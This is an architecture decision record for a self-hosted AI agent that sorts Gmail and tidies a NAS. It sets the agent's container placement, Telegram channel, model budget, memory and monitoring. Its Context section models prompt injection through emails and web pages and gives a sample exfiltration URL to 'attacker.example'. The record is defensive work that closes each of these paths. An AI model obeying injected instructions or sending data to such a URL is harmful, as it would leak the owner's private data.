# ADR-0094: Hermes runs Hermes Agent in its own LXC, talks over Telegram, and cannot send anything out on its own

- **Status:** Accepted
- **Date:** 2026-12-13
- **Builds:** the personal assistant of [ADR-0058](0058-smith-agent-daemon-and-work-container.md)

## Decision

| What | Decision |
|------|----------|
| Software | [Hermes Agent](https://github.com/NousResearch/hermes-agent), by Nous Research |
| What it does in release 5 | Sorts the owner's Gmail and helps clean up the NAS, through the gateways of [ADR-0095](0095-hermes-gateways-for-gmail-and-the-nas.md). It becomes Home Assistant's assistant in release 6 |
| Placement | One LXC `hermes` in `ai`: CT `212`, `192.168.0.212`, 2 cores, 4 GiB, 32 GB. Never in the `smith` LXC ([ADR-0058](0058-smith-agent-daemon-and-work-container.md)) |
| Channel | Telegram only, through a bot of its own. It answers only the owner's chat |
| Model | `gpt-6.1-terra`, through the OpenAI API |
| Budget | About 15 USD a month, as prepaid credit without automatic recharge. An alert at 80% of it |
| Memory | Its built-in memory, and Hindsight in local mode, whose spend counts within the budget. Holographic if the budget does not hold. Not Engram |
| Running code | Its Docker terminal backend, with no network. It sees the NAS as Hermes does: its share `hermes` read-write, the rest read-only. No credential reaches the container |
| Browsing | Only through the egress proxy, to an allowlist in Git. A domain off the list is allowed by the owner for 24 hours with the approval bot ([ADR-0032](0032-hermes-network-egress.md)) |
| The LXC's way out | Only the egress proxy, the OpenAI API and Telegram |
| Gmail and the NAS | Only through the gateways ([ADR-0095](0095-hermes-gateways-for-gmail-and-the-nas.md)). Hermes holds neither the Gmail token nor write access to the NAS beyond its own share |
| Secrets | In its LXC only the OpenAI key, its Telegram bot token, and the password of the NAS user `hermes` ([ADR-0034](0034-per-lxc-secrets.md), [ADR-0095](0095-hermes-gateways-for-gmail-and-the-nas.md)) |
| Web interface | None. Its configuration comes from Git through the deploy |
| Backup | Its data, memory included, by [ADR-0091](0091-service-data-backups.md) |

| Monitoring | How |
|------------|-----|
| Alive | A heartbeat every minute to a textfile metric, as smith's ([ADR-0072](0072-smith-heartbeat-and-probes-of-release-3.md)); an alert after 5 minutes without one |
| Containers | The container state every LXC publishes ([ADR-0049](0049-container-state-as-a-textfile-metric.md)) |
| Spend | Tokens and cost per day; the alert at 80% of the monthly budget |
| Logs | To Loki through Alloy |
| Host memory | An alert when the host uses more than 85% of its memory, unless one exists already |
| Dashboard | A Grafana dashboard `Hermes`, with the gateways of [ADR-0095](0095-hermes-gateways-for-gmail-and-the-nas.md) |

## Context

Hermes will hold the owner's private data and read text written by others: emails from third parties and web pages, which may carry instructions. If it could also send data out, an email could make it leak the owner's data. Each way out is therefore closed by something other than the model's instructions:

| Way out | Closed by |
|---------|-----------|
| Sending an email | The Gmail gateway has no send operation ([ADR-0095](0095-hermes-gateways-for-gmail-and-the-nas.md)) |
| A script that uploads data | The code container has no network |
| Visiting `attacker.example/?data=...` | The egress proxy's allowlist |
| Changing or deleting the owner's files | The NAS gateway, with plans the owner approves |

**Channel.** The owner preferred WhatsApp. Hermes Agent's official WhatsApp path needs a public HTTPS URL for Meta's webhook, which [ADR-0010](0010-vpn-only-access.md) rules out, and cannot message the owner more than 24 hours after their last message without templates Hermes does not support yet. Its unofficial path, Baileys, risks a ban of the number, by Hermes's own documentation ([WhatsApp Cloud API](https://hermes-agent.nousresearch.com/docs/user-guide/messaging/whatsapp-cloud)). Telegram needs neither, and is already the homelab's channel.

**Model and budget.** The owner proposed 10 EUR a month. At the OpenAI prices of 2026-12-13, an estimate of about 1,000 model calls a month (30,000 input tokens each, 80% cached, and 1,000 output) costs about 1.5 USD with `gpt-6-luna`, 13 with `gpt-6.1-terra` and 25 with `gpt-6.2-sol`. The owner chose `gpt-6.1-terra` with about 15 USD. OpenAI warns that the prepaid balance is not an instantaneous cutoff and can go slightly negative, so the alert is what keeps spend in view.

**Memory.** Engram is shared by the owner and smith, which reads public text. What Hermes saved there about the owner would reach smith. Hermes Agent's memory providers were filtered by where they keep data and who maintains them ([memory providers](https://hermes-agent.nousresearch.com/docs/user-guide/features/memory-providers)). A memory plugin runs inside Hermes, with its access.

**Code and browser.** Hermes Agent's Docker backend can run without network (`docker_network: false`), but its browser runs in the same container by default ([configuration](https://hermes-agent.nousresearch.com/docs/user-guide/configuration)). The browser therefore runs apart from that container, through the proxy.

## Consequences

- An email or a page that fools the model still cannot send the owner's data out by these paths.
- Browsing a new site takes an approval at first, until the allowlist settles.
- What Hermes learns is not visible from the owner's coding sessions, nor theirs from Hermes.
- The host goes from about 3 GiB in use to about 10 or 11 GiB with this release, out of 15.5.

## Alternatives rejected

| Alternative | Why not |
|-------------|---------|
| WhatsApp, official | A public URL, against ADR-0010, and no messages after 24 hours |
| WhatsApp, Baileys | Unofficial, and the number can be banned |
| Engram as its memory | Its memories would reach smith |
| Honcho, Supermemory, Mem0 cloud, Memori, RetainDB | The owner's data with a third party |
| OpenViking | Its server inherits every token of Hermes's environment, by Hermes's own documentation |
| ByteRover | Unsupported by Nous Research |
| Free browsing | An injected instruction could send data out by visiting a page |
| A web interface behind Traefik | Another way to command an agent that holds the owner's email |
| `gpt-6-luna` | Weaker plans for the owner to approve |
| `gpt-6.2-sol` | About 25 USD a month at the estimated use |
